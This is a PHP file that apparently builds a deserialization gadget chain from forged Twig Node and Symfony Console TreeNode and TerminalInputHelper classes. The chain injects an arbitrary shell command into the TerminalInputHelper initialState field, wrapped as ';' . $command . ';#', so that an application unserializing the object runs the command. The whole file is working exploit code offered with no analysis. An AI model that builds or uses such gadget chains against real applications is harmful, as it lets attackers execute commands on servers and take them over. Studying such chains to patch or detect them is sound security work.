<?php

namespace Twig\Node
{
    class Node
    {
        protected $nodes;
        protected $attributes = [];

        public function __construct($command)
        {
            $this->nodes = new \Symfony\Component\Console\Helper\TreeNode($command);
        }
    }
}

namespace Symfony\Component\Console\Helper
{
    class TreeNode
    {
        private $value = 'x';
        private $children;

        public function __construct($command)
        {
            $this->children = [[new TerminalInputHelper($command), 'finish']];
        }
    }

    class TerminalInputHelper
    {
        private $withStty = true;
        private $initialState;

        public function __construct($command)
        {
            $this->initialState = ';' . $command . ';#';
        }
    }
}
